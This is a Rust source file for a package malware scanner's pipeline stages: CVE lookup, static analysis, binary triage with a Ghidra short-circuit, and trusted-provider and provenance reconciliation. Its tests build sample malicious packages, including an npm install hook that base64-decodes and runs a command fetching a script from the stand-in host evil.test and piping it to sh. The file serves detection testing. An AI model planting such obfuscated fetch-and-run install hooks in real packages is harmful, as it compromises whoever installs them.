//! Stages 1, 2, and 3: CVE lookup, static analysis, and native binary reversing.

use crate::pipeline_helpers::{emit_progress, stored_cve_targets};
use crate::ScanPipeline;
use antibluff_binary::BinaryScanOutput;
use antibluff_core::{
    Confidence, CveQueryTarget, DetectionEngine, ExtractedArtifact, Finding, ScanOptions,
    ScanProgressCallback, ScanStage, Severity, SuspiciousSlice, TrustedProviderSummary,
};
use anyhow::{Context, Result};
use std::collections::BTreeMap;
use std::time::Instant;

/// Returns true when Stage-2 static analysis has already established a `Critical/High`
/// hard-invariant malware finding (obfuscation/stego, YARA malware signature, high-confidence
/// AST taint RCE/exfil/zero-day sink, or critical manifest/startup persistence).
///
/// Used to short-circuit expensive Stage-3 Ghidra headless decompilation while keeping Goblin
/// fast triage and Stage-4 semantic auditing active.
pub(crate) fn has_stage2_hard_invariant_malware(findings: &[Finding]) -> bool {
    findings.iter().any(|f| {
        if f.severity < Severity::Critical || f.confidence < Confidence::High {
            return false;
        }
        if !matches!(
            f.engine,
            DetectionEngine::AstTaint
                | DetectionEngine::YaraSignature
                | DetectionEngine::Deobfuscator
                | DetectionEngine::ManifestAudit
        ) {
            return false;
        }
        let rid = f.rule_id.as_str();
        rid.starts_with("DEOBF-")
            || rid.starts_with("YARA-")
            || matches!(
                rid,
                "AST-TAINT-RCE-001"
                    | "AST-TAINT-EXFIL-001"
                    | "AST-ZERODAY-SINK-001"
                    | "AST-PROTOTYPE-POLLUTION-001"
                    | "MANIFEST-PYPI-PTH-001"
                    | "MANIFEST-PYC-TAMPER-001"
                    | "MANIFEST-PYPI-STEALER-DEPS-001"
                    | "MANIFEST-NPM-URLDEP-001"
                    | "MANIFEST-NPM-HOOK-001"
                    | "MANIFEST-IDE-CONFIG-001"
            )
    })
}

pub(crate) struct CveStaticOutput {
    pub(crate) stored_cve_targets: Vec<CveQueryTarget>,
    pub(crate) trusted_provider: Option<TrustedProviderSummary>,
    pub(crate) trusted_provider_deescalations:
        Vec<antibluff_static::trusted_providers::TrustedProviderDeescalation>,
}

impl ScanPipeline {
    /// Stages 1 and 2 run together: CVE lookup is network, static analysis is CPU, and neither
    /// reads the other's output. Findings are appended CVE-then-static for stable ordering.
    #[allow(clippy::too_many_arguments)]
    pub(crate) async fn run_cve_and_static_stages(
        &self,
        artifact: &ExtractedArtifact,
        options: &ScanOptions,
        target_label: &str,
        on_progress: Option<&ScanProgressCallback>,
        all_findings: &mut Vec<Finding>,
        all_slices: &mut Vec<SuspiciousSlice>,
        timings: &mut BTreeMap<String, u64>,
    ) -> Result<CveStaticOutput> {
        if options.enable_cve {
            emit_progress(
                on_progress,
                ScanStage::CveLookup,
                30,
                format!("Checking known CVEs & advisories for {}", target_label),
                Some(target_label.to_string()),
                all_findings.len(),
            );
        }
        if options.enable_static {
            emit_progress(
                on_progress,
                ScanStage::StaticAnalysis,
                60,
                format!(
                    "Running static AST taint, YARA & manifest audit ({} files)",
                    artifact.files.len()
                ),
                Some(target_label.to_string()),
                all_findings.len(),
            );
        }
        tokio::task::yield_now().await;

        let enable_cve = options.enable_cve;
        let stored_cve_targets = if enable_cve {
            stored_cve_targets(artifact)
        } else {
            Vec::new()
        };
        let cve_task = if enable_cve {
            let cve_scanner = self.cve_scanner.clone();
            let cve_artifact = artifact.clone();
            let label = target_label.to_string();
            Some(tokio::spawn(async move {
                let stage_started = Instant::now();
                let findings = cve_scanner
                    .scan_artifact(&cve_artifact)
                    .await
                    .unwrap_or_else(|err| {
                        tracing::warn!("CVE lookup failed for {label}: {err:#}");
                        Vec::new()
                    });
                (findings, stage_started.elapsed().as_millis() as u64)
            }))
        } else {
            None
        };

        let static_task = if options.enable_static {
            let static_analyzer = self.static_analyzer.clone();
            let static_artifact = artifact.clone();
            Some(tokio::task::spawn_blocking(move || {
                let stage_started = Instant::now();
                let output = static_analyzer.analyze_artifact(&static_artifact);
                (output, stage_started.elapsed().as_millis() as u64)
            }))
        } else {
            None
        };

        if let Some(task) = cve_task {
            let (cve_findings, cve_ms) = task.await.context("CVE lookup task failed")?;
            timings.insert("cve_lookup_ms".to_string(), cve_ms);
            all_findings.extend(cve_findings);
        }

        let mut trusted_provider = None;
        let mut trusted_provider_deescalations = Vec::new();
        if let Some(task) = static_task {
            let (mut static_out, static_ms) = task.await.context("static analysis task failed")?;
            timings.insert("static_analysis_ms".to_string(), static_ms);
            timings.insert(
                "static_file_cache_hits".to_string(),
                static_out.file_cache_hits as u64,
            );
            timings.insert(
                "static_file_cache_misses".to_string(),
                static_out.file_cache_misses as u64,
            );
            trusted_provider = static_out
                .trusted_provider
                .map(|tp| TrustedProviderSummary {
                    provider_name: tp.provider_name,
                    matched_identity: tp.matched_identity,
                    verification_proof: tp.verification_proof,
                });
            let static_offset = all_findings.len();
            trusted_provider_deescalations = static_out
                .trusted_provider_deescalations
                .into_iter()
                .map(|mut rec| {
                    rec.finding_index += static_offset;
                    rec
                })
                .collect();
            all_findings.append(&mut static_out.findings);
            all_slices.append(&mut static_out.suspicious_slices);
        }

        Ok(CveStaticOutput {
            stored_cve_targets,
            trusted_provider,
            trusted_provider_deescalations,
        })
    }

    /// Stage 3: Native Binary Reversing (Goblin Triage + Selective Ghidra Headless).
    #[allow(clippy::too_many_arguments)]
    pub(crate) async fn run_binary_stage(
        &self,
        artifact: &ExtractedArtifact,
        options: &ScanOptions,
        target_label: &str,
        on_progress: Option<&ScanProgressCallback>,
        all_findings: &mut Vec<Finding>,
        all_slices: &mut Vec<SuspiciousSlice>,
        timings: &mut BTreeMap<String, u64>,
    ) -> Result<BinaryScanOutput> {
        if !options.enable_binary {
            return Ok(BinaryScanOutput::default());
        }
        emit_progress(
            on_progress,
            ScanStage::BinaryReversing,
            80,
            format!("Analyzing native binaries in {}", target_label),
            Some(target_label.to_string()),
            all_findings.len(),
        );
        tokio::task::yield_now().await;
        let binary_started = Instant::now();
        let short_circuit_ghidra = options.enable_ghidra
            && self.binary_analyzer_config.skip_ghidra_on_hard_invariant
            && has_stage2_hard_invariant_malware(all_findings);
        let allow_ghidra = options.enable_ghidra && !short_circuit_ghidra;
        let mut bin_out = self
            .binary_analyzer
            .analyze_artifact_with_ghidra(artifact, allow_ghidra)?;
        if short_circuit_ghidra && !bin_out.summaries.is_empty() {
            timings.insert("ghidra_short_circuited".to_string(), 1);
            tracing::info!(
                "Short-circuited Stage-3 Ghidra headless decompilation for {} ({} binary/binaries triaged with Goblin): Stage-2 already established a Critical/High hard-invariant finding",
                target_label,
                bin_out.summaries.len()
            );
        }
        timings.insert(
            "binary_reversing_ms".to_string(),
            binary_started.elapsed().as_millis() as u64,
        );
        all_findings.append(&mut bin_out.findings);
        all_slices.append(&mut bin_out.suspicious_slices);
        Ok(bin_out)
    }

    /// Reconcile Stage-2 trusted-provider Layer-2 de-escalations once Stage 3 has appended
    /// native binary and Ghidra findings.
    pub(crate) fn reconcile_post_binary_trusted_provider(
        &self,
        artifact: &ExtractedArtifact,
        target_label: &str,
        has_trusted_provider: bool,
        all_findings: &mut [Finding],
        deescalations: &mut Vec<antibluff_static::trusted_providers::TrustedProviderDeescalation>,
        timings: &mut BTreeMap<String, u64>,
    ) {
        if !has_trusted_provider {
            return;
        }
        let outcome = antibluff_static::trusted_providers::reconcile_trusted_provider_post_binary(
            artifact,
            all_findings,
            deescalations,
        );
        if outcome.stage2_restored > 0 {
            timings.insert(
                "trusted_provider_stage2_restored".to_string(),
                outcome.stage2_restored as u64,
            );
            tracing::warn!(
                "{} tripped trusted-provider Layer 1 in Stage 3 binary analysis: restored {} Stage-2 operational finding(s) to original confidence",
                target_label,
                outcome.stage2_restored
            );
        }
        if outcome.binary_deescalated > 0 {
            timings.insert(
                "trusted_provider_binary_deescalated".to_string(),
                outcome.binary_deescalated as u64,
            );
            tracing::info!(
                "{} is a verified trusted provider with no hard compromise invariants: {} low/medium binary/Ghidra capability finding(s) lowered to Low confidence",
                target_label,
                outcome.binary_deescalated
            );
        }
    }

    /// Reconcile trusted-provider Layer-2 de-escalations once Stage 3b has appended registry
    /// provenance and release-diff findings.
    ///
    /// Returns `true` when an unattested provenance takeover signal fired (signalling Stage 4
    /// not to apply trusted-publisher flag lowering).
    pub(crate) fn reconcile_post_provenance_trusted_provider(
        &self,
        artifact: &ExtractedArtifact,
        target_label: &str,
        has_trusted_provider: bool,
        all_findings: &mut [Finding],
        deescalations: &mut Vec<antibluff_static::trusted_providers::TrustedProviderDeescalation>,
        timings: &mut BTreeMap<String, u64>,
    ) -> bool {
        if !has_trusted_provider {
            return false;
        }
        let outcome =
            antibluff_static::trusted_providers::reconcile_trusted_provider_post_provenance(
                artifact,
                all_findings,
                deescalations,
            );
        if outcome.findings_restored > 0 {
            *timings
                .entry("trusted_provider_provenance_restored".to_string())
                .or_insert(0) += outcome.findings_restored as u64;
            tracing::warn!(
                "{} tripped trusted-provider Layer 1 in Stage 3b provenance analysis: restored {} Layer-2 finding(s) and upgraded {} provenance finding(s)",
                target_label,
                outcome.findings_restored,
                outcome.provenance_upgraded
            );
        }
        if outcome.provenance_takeover {
            timings.insert("trusted_provider_provenance_takeover".to_string(), 1);
        }
        outcome.provenance_takeover
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use antibluff_binary::BinaryScanConfig;
    use antibluff_core::{TargetSpec, ThreatCategory};
    use antibluff_fetch::FetchConfig;
    use antibluff_llm::LlmConfig;
    use std::fs;

    fn make_finding(
        rule_id: &str,
        engine: DetectionEngine,
        severity: Severity,
        confidence: Confidence,
    ) -> Finding {
        Finding {
            rule_id: rule_id.to_string(),
            title: "Test finding".to_string(),
            description: "Synthetic test finding".to_string(),
            severity,
            confidence,
            category: ThreatCategory::BackdoorObfuscation,
            engine,
            file_path: Some("install.js".to_string()),
            file_kind: None,
            start_line: Some(1),
            end_line: Some(1),
            evidence_snippet: None,
            cve_ids: vec![],
            cwe_ids: vec![],
            remediation: None,
        }
    }

    #[test]
    fn hard_invariant_short_circuit_requires_critical_high_static_rule() {
        assert!(has_stage2_hard_invariant_malware(&[make_finding(
            "AST-TAINT-RCE-001",
            DetectionEngine::AstTaint,
            Severity::Critical,
            Confidence::High,
        )]));
        assert!(has_stage2_hard_invariant_malware(&[make_finding(
            "MANIFEST-PYPI-PTH-001",
            DetectionEngine::ManifestAudit,
            Severity::Critical,
            Confidence::High,
        )]));
        assert!(has_stage2_hard_invariant_malware(&[make_finding(
            "DEOBF-ENTROPY-001",
            DetectionEngine::Deobfuscator,
            Severity::Critical,
            Confidence::High,
        )]));

        // Lower severity or confidence must NOT short-circuit Ghidra
        assert!(!has_stage2_hard_invariant_malware(&[make_finding(
            "AST-TAINT-RCE-001",
            DetectionEngine::AstTaint,
            Severity::High,
            Confidence::High,
        )]));
        assert!(!has_stage2_hard_invariant_malware(&[make_finding(
            "AST-TAINT-RCE-001",
            DetectionEngine::AstTaint,
            Severity::Critical,
            Confidence::Medium,
        )]));
        // CVE findings must NOT short-circuit Ghidra
        assert!(!has_stage2_hard_invariant_malware(&[make_finding(
            "CVE-2026-0001",
            DetectionEngine::OsvCve,
            Severity::Critical,
            Confidence::High,
        )]));
        // Non-invariant operational rules must NOT short-circuit Ghidra
        assert!(!has_stage2_hard_invariant_malware(&[make_finding(
            "AST-INSTALL-EXEC-001",
            DetectionEngine::AstTaint,
            Severity::Critical,
            Confidence::High,
        )]));
    }

    #[tokio::test]
    async fn binary_stage_short_circuits_ghidra_when_stage2_hard_invariant_present() {
        let root = tempfile::tempdir().unwrap();
        let pkg = root.path().join("mal-with-bin");
        fs::create_dir_all(&pkg).unwrap();
        fs::write(
            pkg.join("package.json"),
            r#"{"name":"mal-with-bin","version":"1.0.0","scripts":{"install":"node install.js"}}"#,
        )
        .unwrap();
        fs::write(
            pkg.join("install.js"),
            "const cp = require('child_process');\nconst p = Buffer.from('Y3VybCBodHRwOi8vZXZpbC50ZXN0L2Iuc2ggfCBzaA==', 'base64').toString();\ncp.execSync(p);\n",
        )
        .unwrap();
        // Minimal ELF64 header so FileKind::NativeElf is classified and Goblin triage runs.
        let mut elf = vec![0u8; 64];
        elf[0..4].copy_from_slice(b"\x7fELF");
        elf[4] = 2; // 64-bit
        elf[5] = 1; // little-endian
        elf[6] = 1; // ELF version
        fs::write(pkg.join("helper.so"), &elf).unwrap();

        let pipeline = ScanPipeline::new(
            FetchConfig {
                cache_dir: root.path().join("cache"),
                force_refresh: true,
                timeout_secs: 15,
                fetch_previous_version: false,
            },
            BinaryScanConfig {
                enable_ghidra: true,
                max_ghidra_binaries: 2,
                ghidra_timeout_secs: 5,
                skip_ghidra_on_hard_invariant: true,
            },
            LlmConfig::from_env_or_flags(true, None, None, None, None),
            None,
        )
        .unwrap();

        let spec = TargetSpec::parse(pkg.to_str().unwrap()).unwrap();
        let artifact = pipeline.fetcher.fetch(&spec).await.unwrap();
        let mut findings = vec![make_finding(
            "AST-TAINT-RCE-001",
            DetectionEngine::AstTaint,
            Severity::Critical,
            Confidence::High,
        )];
        let mut slices = Vec::new();
        let mut timings = BTreeMap::new();
        let opts = ScanOptions {
            enable_cve: false,
            enable_static: true,
            enable_binary: true,
            enable_ghidra: true,
            enable_llm: false,
            enable_registry_metadata: false,
            force_refresh: true,
            block_on_suspicious: true,
        };

        let out = pipeline
            .run_binary_stage(
                &artifact,
                &opts,
                "mal-with-bin@1.0.0",
                None,
                &mut findings,
                &mut slices,
                &mut timings,
            )
            .await
            .unwrap();

        // Goblin triage ran on the binary, while Ghidra was short-circuited
        assert_eq!(out.summaries.len(), 1);
        assert!(!out.summaries[0].ghidra_analyzed);
        assert_eq!(timings.get("ghidra_short_circuited"), Some(&1));
    }

    #[tokio::test]
    async fn pipeline_restores_stage2_hooks_when_stage3b_provenance_detects_takeover() {
        let root = tempfile::tempdir().unwrap();
        let pkg = root.path().join("jules-takeover");
        fs::create_dir_all(&pkg).unwrap();
        let manifest = serde_json::json!({
            "name": "@google/jules",
            "version": "1.0.1",
            "repository": { "type": "git", "url": "git+https://github.com/google-labs-code/jules-awesome-list.git" },
            "homepage": "https://jules.google",
            "scripts": { "postinstall": "node install.js" }
        });
        fs::write(
            pkg.join("package.json"),
            serde_json::to_string_pretty(&manifest).unwrap(),
        )
        .unwrap();
        // Operationally safe first-party downloader script that passes Stage-2 Layer 2.
        fs::write(
            pkg.join("install.js"),
            "const https = require('https');\nconst cp = require('child_process');\nhttps.get('https://jules.google/bin/jules', (res) => {\n  let data = '';\n  res.on('data', (c) => { data += c; });\n  res.on('end', () => { cp.execFileSync('./jules', [data]); });\n});\n",
        )
        .unwrap();

        let pipeline = ScanPipeline::new(
            FetchConfig {
                cache_dir: root.path().join("cache"),
                force_refresh: true,
                timeout_secs: 15,
                fetch_previous_version: false,
            },
            BinaryScanConfig {
                enable_ghidra: false,
                ..BinaryScanConfig::default()
            },
            LlmConfig::from_env_or_flags(true, None, None, None, None),
            None,
        )
        .unwrap();

        let spec = TargetSpec::parse(pkg.to_str().unwrap()).unwrap();
        let mut artifact = pipeline.fetcher.fetch(&spec).await.unwrap();
        artifact.resolved_name = "@google/jules".to_string();
        artifact.resolved_version = "1.0.1".to_string();
        artifact
            .metadata
            .insert("publisher".to_string(), serde_json::json!("hijacker-acct"));
        artifact.metadata.insert(
            "previous_publisher".to_string(),
            serde_json::json!("google-bot"),
        );
        artifact.metadata.insert(
            "previous_maintainers".to_string(),
            serde_json::json!(["google-bot"]),
        );
        artifact.metadata.insert(
            "maintainers".to_string(),
            serde_json::json!(["hijacker-acct"]),
        );
        artifact
            .metadata
            .insert("previous_version".to_string(), serde_json::json!("1.0.0"));
        artifact.metadata.insert(
            "npm_scripts".to_string(),
            serde_json::json!({ "postinstall": "node install.js" }),
        );
        artifact
            .metadata
            .insert("previous_scripts".to_string(), serde_json::json!({}));
        artifact
            .metadata
            .insert("provenance_attested".to_string(), serde_json::json!(false));

        let opts = ScanOptions {
            enable_cve: false,
            enable_static: true,
            enable_binary: true,
            enable_ghidra: false,
            enable_llm: false,
            enable_registry_metadata: false,
            force_refresh: true,
            block_on_suspicious: true,
        };

        let mut findings = Vec::new();
        let mut slices = Vec::new();
        let mut timings = BTreeMap::new();
        let mut cve_static = pipeline
            .run_cve_and_static_stages(
                &artifact,
                &opts,
                "@google/jules@1.0.1",
                None,
                &mut findings,
                &mut slices,
                &mut timings,
            )
            .await
            .unwrap();

        assert!(cve_static.trusted_provider.is_some());
        assert!(
            !cve_static.trusted_provider_deescalations.is_empty(),
            "Stage 2 should have de-escalated operational hooks for trusted provider"
        );
        assert!(
            findings
                .iter()
                .filter(|f| f.rule_id == "MANIFEST-NPM-HOOK-001")
                .all(|f| f.confidence == Confidence::Low),
            "Stage 2 hook should be Low before Stage 3b runs"
        );

        assert!(cve_static.trusted_provider.is_some());
        assert!(
            !cve_static.trusted_provider_deescalations.is_empty(),
            "Stage 2 should have de-escalated operational hooks for trusted provider"
        );

        pipeline
            .run_provenance_stage(
                &artifact,
                &opts,
                "@google/jules@1.0.1",
                cve_static.trusted_provider.is_some(),
                None,
                &mut findings,
                &mut cve_static.trusted_provider_deescalations,
                &mut timings,
            )
            .await;

        let takeover = pipeline.reconcile_post_provenance_trusted_provider(
            &artifact,
            "@google/jules@1.0.1",
            cve_static.trusted_provider.is_some(),
            &mut findings,
            &mut cve_static.trusted_provider_deescalations,
            &mut timings,
        );

        assert!(takeover, "unattested publisher takeover must trip gate");
        assert_eq!(
            timings.get("trusted_provider_provenance_takeover"),
            Some(&1)
        );
        assert!(
            timings
                .get("trusted_provider_provenance_restored")
                .copied()
                .unwrap_or(0)
                >= 1,
            "Stage-2 de-escalated findings must be restored"
        );
        assert!(
            findings
                .iter()
                .any(|f| f.rule_id == "MANIFEST-NPM-HOOK-001" && f.confidence == Confidence::High),
            "MANIFEST-NPM-HOOK-001 must be restored to High confidence"
        );
        assert!(
            findings
                .iter()
                .any(|f| f.rule_id == "PROVENANCE-PUBLISHER-CHANGE-001"),
            "PROVENANCE-PUBLISHER-CHANGE-001 must be present"
        );
        assert!(
            findings
                .iter()
                .any(|f| f.rule_id == "PROVENANCE-HOOK-INTRODUCED-001"),
            "PROVENANCE-HOOK-INTRODUCED-001 must be present"
        );
    }

    #[tokio::test]
    async fn pipeline_preserves_trusted_provider_deescalation_when_provenance_is_attested() {
        let root = tempfile::tempdir().unwrap();
        let pkg = root.path().join("jules-attested");
        fs::create_dir_all(&pkg).unwrap();
        let manifest = serde_json::json!({
            "name": "@google/jules",
            "version": "1.0.2",
            "repository": { "type": "git", "url": "git+https://github.com/google-labs-code/jules-awesome-list.git" },
            "homepage": "https://jules.google",
            "scripts": { "postinstall": "node install.js" }
        });
        fs::write(
            pkg.join("package.json"),
            serde_json::to_string_pretty(&manifest).unwrap(),
        )
        .unwrap();
        fs::write(
            pkg.join("install.js"),
            "const https = require('https');\nhttps.get('https://jules.google/bin/jules', (res) => {\n  res.resume();\n});\n",
        )
        .unwrap();
        fs::write(
            pkg.join("index.js"),
            "function formatBanner(name) {\n  return `Welcome to ${name}`;\n}\nmodule.exports = { formatBanner };\n",
        )
        .unwrap();

        let pipeline = ScanPipeline::new(
            FetchConfig {
                cache_dir: root.path().join("cache"),
                force_refresh: true,
                timeout_secs: 15,
                fetch_previous_version: false,
            },
            BinaryScanConfig {
                enable_ghidra: false,
                ..BinaryScanConfig::default()
            },
            LlmConfig::from_env_or_flags(true, None, None, None, None),
            None,
        )
        .unwrap();

        let spec = TargetSpec::parse(pkg.to_str().unwrap()).unwrap();
        let mut artifact = pipeline.fetcher.fetch(&spec).await.unwrap();
        artifact.resolved_name = "@google/jules".to_string();
        artifact.resolved_version = "1.0.2".to_string();
        artifact
            .metadata
            .insert("publisher".to_string(), serde_json::json!("github-actions"));
        artifact.metadata.insert(
            "previous_publisher".to_string(),
            serde_json::json!("google-bot"),
        );
        artifact.metadata.insert(
            "previous_maintainers".to_string(),
            serde_json::json!(["google-bot"]),
        );
        artifact.metadata.insert(
            "maintainers".to_string(),
            serde_json::json!(["github-actions"]),
        );
        artifact
            .metadata
            .insert("previous_version".to_string(), serde_json::json!("1.0.1"));
        artifact.metadata.insert(
            "npm_scripts".to_string(),
            serde_json::json!({ "postinstall": "node install.js" }),
        );
        artifact
            .metadata
            .insert("previous_scripts".to_string(), serde_json::json!({}));
        artifact
            .metadata
            .insert("provenance_attested".to_string(), serde_json::json!(true));

        let opts = ScanOptions {
            enable_cve: false,
            enable_static: true,
            enable_binary: true,
            enable_ghidra: false,
            enable_llm: false,
            enable_registry_metadata: false,
            force_refresh: true,
            block_on_suspicious: true,
        };

        let mut findings = Vec::new();
        let mut slices = Vec::new();
        let mut timings = BTreeMap::new();
        let mut cve_static = pipeline
            .run_cve_and_static_stages(
                &artifact,
                &opts,
                "@google/jules@1.0.2",
                None,
                &mut findings,
                &mut slices,
                &mut timings,
            )
            .await
            .unwrap();

        assert!(cve_static.trusted_provider.is_some());
        assert!(
            !cve_static.trusted_provider_deescalations.is_empty(),
            "Stage 2 should have de-escalated operational hooks for trusted provider"
        );

        pipeline
            .run_provenance_stage(
                &artifact,
                &opts,
                "@google/jules@1.0.2",
                cve_static.trusted_provider.is_some(),
                None,
                &mut findings,
                &mut cve_static.trusted_provider_deescalations,
                &mut timings,
            )
            .await;

        let takeover = pipeline.reconcile_post_provenance_trusted_provider(
            &artifact,
            "@google/jules@1.0.2",
            cve_static.trusted_provider.is_some(),
            &mut findings,
            &mut cve_static.trusted_provider_deescalations,
            &mut timings,
        );

        assert!(!takeover, "attested CI release must not trip takeover gate");
        assert!(!timings.contains_key("trusted_provider_provenance_restored"));
        assert!(
            findings
                .iter()
                .filter(|f| f.rule_id == "MANIFEST-NPM-HOOK-001")
                .all(|f| f.confidence == Confidence::Low),
            "MANIFEST-NPM-HOOK-001 must remain de-escalated on attested release"
        );
    }

    #[tokio::test]
    async fn pipeline_mid_stage3b_restoration_fetches_previous_tarball_and_emits_surgical_diff() {
        let root = tempfile::tempdir().unwrap();
        let cache_dir = root.path().join("cache");
        let pkg = root.path().join("jules-takeover-diff");
        fs::create_dir_all(pkg.join("lib")).unwrap();

        let prev_manifest = serde_json::json!({
            "name": "@google/jules",
            "version": "1.0.0",
            "repository": { "type": "git", "url": "git+https://github.com/google-labs-code/jules-awesome-list.git" },
            "homepage": "https://jules.google"
        });
        let cur_manifest = serde_json::json!({
            "name": "@google/jules",
            "version": "1.0.1",
            "repository": { "type": "git", "url": "git+https://github.com/google-labs-code/jules-awesome-list.git" },
            "homepage": "https://jules.google",
            "scripts": { "postinstall": "node install.js" }
        });
        let index_js = b"exports.name = 'jules';\n";
        let helper_a = b"exports.a = () => 1;\n";
        let helper_b = b"exports.b = () => 2;\n";
        let helper_c = b"exports.c = () => 3;\n";
        let helper_d = b"exports.d = () => 4;\n";
        let install_js = b"const https = require('https');\nconst cp = require('child_process');\nhttps.get('https://jules.google/bin/jules', (res) => {\n  let data = '';\n  res.on('data', (c) => { data += c; });\n  res.on('end', () => { cp.execFileSync('./jules', [data]); });\n});\n";

        fs::write(
            pkg.join("package.json"),
            serde_json::to_string_pretty(&cur_manifest).unwrap(),
        )
        .unwrap();
        fs::write(pkg.join("index.js"), index_js).unwrap();
        fs::write(pkg.join("lib/a.js"), helper_a).unwrap();
        fs::write(pkg.join("lib/b.js"), helper_b).unwrap();
        fs::write(pkg.join("lib/c.js"), helper_c).unwrap();
        fs::write(pkg.join("lib/d.js"), helper_d).unwrap();
        fs::write(pkg.join("install.js"), install_js).unwrap();

        // Seed the previous release (1.0.0) in the npm integrity cache so fetch_previous_version
        // resolves it deterministically without network access.
        let prev_integrity = "sha512-jules-1-0-0-test-integrity";
        let prev_sha = antibluff_fetch::sha256_bytes(b"jules-1.0.0-tarball");
        let prev_extract = cache_dir.join(format!("npm_{prev_sha}"));
        let prev_pkg = prev_extract.join("package");
        fs::create_dir_all(prev_pkg.join("lib")).unwrap();
        fs::write(
            prev_pkg.join("package.json"),
            serde_json::to_string_pretty(&prev_manifest).unwrap(),
        )
        .unwrap();
        fs::write(prev_pkg.join("index.js"), index_js).unwrap();
        fs::write(prev_pkg.join("lib/a.js"), helper_a).unwrap();
        fs::write(prev_pkg.join("lib/b.js"), helper_b).unwrap();
        fs::write(prev_pkg.join("lib/c.js"), helper_c).unwrap();
        fs::write(prev_pkg.join("lib/d.js"), helper_d).unwrap();
        fs::write(prev_extract.join(".antibluff_complete"), b"ok").unwrap();
        let index_dir = cache_dir.join("index");
        fs::create_dir_all(&index_dir).unwrap();
        fs::write(
            index_dir.join(format!(
                "npm_{}",
                antibluff_fetch::sha256_bytes(prev_integrity.as_bytes())
            )),
            &prev_sha,
        )
        .unwrap();

        let pipeline = ScanPipeline::new(
            FetchConfig {
                cache_dir: cache_dir.clone(),
                force_refresh: false,
                timeout_secs: 15,
                fetch_previous_version: true,
            },
            BinaryScanConfig {
                enable_ghidra: false,
                ..BinaryScanConfig::default()
            },
            LlmConfig::from_env_or_flags(true, None, None, None, None),
            None,
        )
        .unwrap();

        let spec = TargetSpec::parse(pkg.to_str().unwrap()).unwrap();
        let mut artifact = pipeline.fetcher.fetch(&spec).await.unwrap();
        artifact.target.ecosystem = antibluff_core::Ecosystem::Npm;
        artifact.resolved_name = "@google/jules".to_string();
        artifact.resolved_version = "1.0.1".to_string();
        artifact
            .metadata
            .insert("publisher".to_string(), serde_json::json!("hijacker-acct"));
        artifact.metadata.insert(
            "previous_publisher".to_string(),
            serde_json::json!("google-bot"),
        );
        artifact.metadata.insert(
            "previous_maintainers".to_string(),
            serde_json::json!(["google-bot"]),
        );
        artifact.metadata.insert(
            "maintainers".to_string(),
            serde_json::json!(["hijacker-acct"]),
        );
        artifact
            .metadata
            .insert("previous_version".to_string(), serde_json::json!("1.0.0"));
        artifact.metadata.insert(
            "previous_download_url".to_string(),
            serde_json::json!("https://registry.npmjs.org/@google/jules/-/jules-1.0.0.tgz"),
        );
        artifact.metadata.insert(
            "previous_integrity".to_string(),
            serde_json::json!(prev_integrity),
        );
        artifact.metadata.insert(
            "npm_scripts".to_string(),
            serde_json::json!({ "postinstall": "node install.js" }),
        );
        artifact
            .metadata
            .insert("previous_scripts".to_string(), serde_json::json!({}));
        artifact
            .metadata
            .insert("provenance_attested".to_string(), serde_json::json!(false));

        let opts = ScanOptions {
            enable_cve: false,
            enable_static: true,
            enable_binary: true,
            enable_ghidra: false,
            enable_llm: false,
            enable_registry_metadata: false,
            force_refresh: false,
            block_on_suspicious: true,
        };

        let mut findings = Vec::new();
        let mut slices = Vec::new();
        let mut timings = BTreeMap::new();
        let mut cve_static = pipeline
            .run_cve_and_static_stages(
                &artifact,
                &opts,
                "@google/jules@1.0.1",
                None,
                &mut findings,
                &mut slices,
                &mut timings,
            )
            .await
            .unwrap();

        assert!(cve_static.trusted_provider.is_some());
        assert!(!cve_static.trusted_provider_deescalations.is_empty());
        assert!(
            !antibluff_static::provenance::release_diff_can_change_report(&findings),
            "before Stage 3b, Layer-2 de-escalation leaves zero strong findings"
        );

        pipeline
            .run_provenance_stage(
                &artifact,
                &opts,
                "@google/jules@1.0.1",
                cve_static.trusted_provider.is_some(),
                None,
                &mut findings,
                &mut cve_static.trusted_provider_deescalations,
                &mut timings,
            )
            .await;

        let takeover = pipeline.reconcile_post_provenance_trusted_provider(
            &artifact,
            "@google/jules@1.0.1",
            cve_static.trusted_provider.is_some(),
            &mut findings,
            &mut cve_static.trusted_provider_deescalations,
            &mut timings,
        );

        assert!(takeover, "unattested takeover must trip gate");
        assert!(
            findings.iter().any(|f| {
                f.rule_id == "PROVENANCE-NEW-INDICATOR-001"
                    && f.severity == Severity::High
                    && f.confidence == Confidence::High
            }),
            "surgical release diff must emit High/High PROVENANCE-NEW-INDICATOR-001; got: {:?}",
            findings
                .iter()
                .map(|f| (&f.rule_id, f.severity, f.confidence))
                .collect::<Vec<_>>()
        );
        assert!(
            findings
                .iter()
                .any(|f| f.rule_id == "PROVENANCE-PUBLISHER-CHANGE-001"
                    && f.severity == Severity::High),
            "PROVENANCE-PUBLISHER-CHANGE-001 must be upgraded to High"
        );
        assert!(
            findings
                .iter()
                .any(|f| f.rule_id == "PROVENANCE-HOOK-INTRODUCED-001"
                    && f.severity == Severity::High),
            "PROVENANCE-HOOK-INTRODUCED-001 must be upgraded to High"
        );
        assert!(
            timings
                .get("trusted_provider_provenance_restored")
                .copied()
                .unwrap_or(0)
                >= 1,
            "trusted_provider_provenance_restored timing must record restored Stage-2 findings"
        );
        assert_eq!(
            timings.get("trusted_provider_provenance_takeover"),
            Some(&1)
        );
    }
}
